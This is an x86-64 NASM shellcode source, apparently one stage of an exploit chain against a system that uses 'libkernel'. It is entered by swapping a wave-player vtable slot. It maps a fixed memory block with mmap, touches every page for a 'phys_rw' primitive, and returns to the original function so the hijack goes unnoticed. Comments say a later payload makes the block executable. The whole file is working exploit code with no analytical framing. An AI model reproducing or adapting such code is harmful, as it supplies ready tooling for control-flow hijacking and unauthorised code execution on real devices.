; VI-Radio own block bootstrap (R1) — 256 B, self-contained, data at +0xC0.
; Replaces asm/ownload.asm. Entered via one-shot wave-player vtable slot-0 swap.
; Behaviour: lock cmpxchg [flag],0->1 -> save caller-saved regs -> call [fn_mmap]
; with addr = [blk] (the page-aligned block base VALUE, not its address) and
; len = [size] -> store result -> success iff rax == [blk] -> touch every page,
; else __error (null-checked) for errno -> set flag=2 -> jmp [old] on EVERY call.
; nasm -f bin -o own_block_bootstrap.bin own_block_bootstrap.asm

BITS 64

%define BM_WINDOW_SZ   256
%define BM_OFF_FLAG    0xC0
%define BM_OFF_ERR     0xC4
%define BM_OFF_RESULT  0xC8
%define BM_OFF_OLD     0xD0
%define BM_OFF_FN_MMAP 0xD8
%define BM_OFF_FN_ERR  0xE0
%define BM_OFF_BLK     0xE8
%define BM_OFF_SIZE    0xF0

%define MMAP_FLAGS     0x5012      ; MAP_ANON|MAP_EXCL|MAP_FIXED|MAP_PRIVATE
%define PAGE_SZ        0x1000

org 0

entry:
    ; One-shot guard: lock cmpxchg [flag], 1 (0 -> 1, only one winner)
    ; cmpxchg compares EAX with [flag]; expected-old (free) value is 0.
    xor     eax, eax              ; expected = 0
    mov     ecx, 1                ; new = 1
    lock cmpxchg [rel flag], ecx  ; if [flag]==0: [flag]=1, ZF=1; else ZF=0, EAX=[flag]
    jne     .already_running      ; if ZF=0 (flag was not 0), another thread won

    ; Winner: save all caller-saved registers (x86-64 SysV ABI)
    push    rax
    push    rcx
    push    rdx
    push    rsi
    push    rdi
    push    r8
    push    r9
    push    r10
    push    r11
    push    rbp
    mov     rbp, rsp
    and     rsp, -16              ; 16-byte stack alignment for call

    ; Load arguments for mmap from our data block
    mov     rdi, [rel blk]        ; addr = VALUE at blk (page-aligned block base)
    mov     rsi, [rel size]       ; len = VALUE at size (0x40000)
    mov     edx, 3                ; prot = RW (PROT_READ|PROT_WRITE); RWX set by payload after map
    mov     ecx, MMAP_FLAGS       ; flags = 0x5012
    or      r8, -1                ; fd = -1
    xor     r9d, r9d              ; offset = 0
    call    [rel fn_mmap]         ; rax = mmap result (or negative errno)

    mov     [rel result], rax     ; store result first (NO push: rsp stays 16-aligned)

    ; Success = returned pointer equals the requested block base (MAP_FIXED)
    cmp     rax, [rel blk]
    jne     .failed

    ; Touch every page of the mapped block so phys_rw finds them
    mov     rdx, 0
.touch_loop:
    cmp     rdx, [rel size]
    jge     .touch_done
    mov     byte [rax + rdx], 0
    add     rdx, PAGE_SZ
    jmp     .touch_loop
.touch_done:
    jmp     .done

.failed:
    ; Record errno only if __error is non-null (nothing pushed since and rsp,-16)
    mov     rax, [rel fn_error]
    test    rax, rax
    jz      .done
    call    rax                   ; rax = &errno
    mov     eax, [rax]            ; eax = *errno
    mov     [rel err], eax        ; store errno

.done:
    ; Signal completion: flag = 2
    mov     dword [rel flag], 2

    ; Restore stack and registers
    mov     rsp, rbp
    pop     rbp
    pop     r11
    pop     r10
    pop     r9
    pop     r8
    pop     rdi
    pop     rsi
    pop     rdx
    pop     rcx
    pop     rax

.already_running:
    ; EVERY call (winner or loser) jumps to the original entry so audio never stalls
    jmp     [rel old]

; --- Data at EXACTLY +0xC0 (must match block_mapper.h BM_OFF_*) ---
; (nasm has no .org; pad the code region so flag lands at 0xC0)
times BM_OFF_FLAG - ($ - $$) db 0
flag:       dd 0                ; +0xC0: u32 (0=free, 1=running, 2=done)
err:        dd 0                ; +0xC4: u32 errno
result:     dq 0                ; +0xC8: u64 mmap return
old:        dq 0                ; +0xD0: u64 original vtable slot 0
fn_mmap:    dq 0                ; +0xD8: u64 libkernel mmap
fn_error:   dq 0                ; +0xE0: u64 libkernel __error
blk:        dq 0                ; +0xE8: u64 target block base
size:       dq 0x40000          ; +0xF0: u64 target block size

; Pad to exactly 256 bytes (0x100)
times BM_WINDOW_SZ - ($ - $$) db 0
